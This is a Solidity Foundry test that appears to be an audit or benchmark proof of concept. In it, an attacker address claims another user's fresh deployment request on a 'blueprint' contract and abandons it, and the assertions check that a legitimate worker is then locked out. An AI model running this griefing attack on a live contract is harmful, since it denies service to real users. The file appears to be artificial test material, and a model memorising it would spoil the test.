// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_213_L10_r1 is ExhibitHarness {
    function _setup() internal {
        // admin config not needed for NFT path, but set NFT contract for realism
        // no-op
    }

    function _makeRequest(address user, uint256 tokenId) internal returns (bytes32 reqId) {
        vm.startPrank(user);
        reqId = blueprint.createProjectIDAndDeploymentRequest(
            bytes32(uint256(tokenId) << 200), "proposal", "https://server"
        );
        vm.stopPrank();
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_none", 1);

        address user2 = makeAddr("user2");
        address user3 = makeAddr("user3");
        address worker2 = makeAddr("worker2");
        address attacker = makeAddr("attacker");

        // probe before: legit worker picks up a fresh open request
        bytes32 req2 = _makeRequest(user2, 1);
        bytes32 req3 = _makeRequest(user3, 2);

        vm.prank(worker2);
        (bool okBefore,) = address(blueprint).call(
            abi.encodeWithSelector(blueprint.submitDeploymentRequest.selector, bytes32(uint256(1) << 200), req2)
        );
        _probe("workerPickup", address(blueprint), abi.encodeWithSelector(blueprint.submitDeploymentRequest.selector, bytes32(uint256(2) << 200), req3));
        assertTrue(okBefore, "probe before failed");

        // attack: attacker picks up user3's fresh request and abandons it
        vm.prank(attacker);
        (bool okAtk,) = address(blueprint).call(
            abi.encodeWithSelector(blueprint.submitDeploymentRequest.selector, bytes32(uint256(2) << 200), req3)
        );
        assertTrue(okAtk, "attacker pickup failed");

        // probe after: legit worker can no longer pick up that request
        vm.prank(worker2);
        (bool okAfter,) = address(blueprint).call(
            abi.encodeWithSelector(blueprint.submitDeploymentRequest.selector, bytes32(uint256(2) << 200), req3)
        );
        assertFalse(okAfter, "worker still able to pick up - no DoS");
    }
}
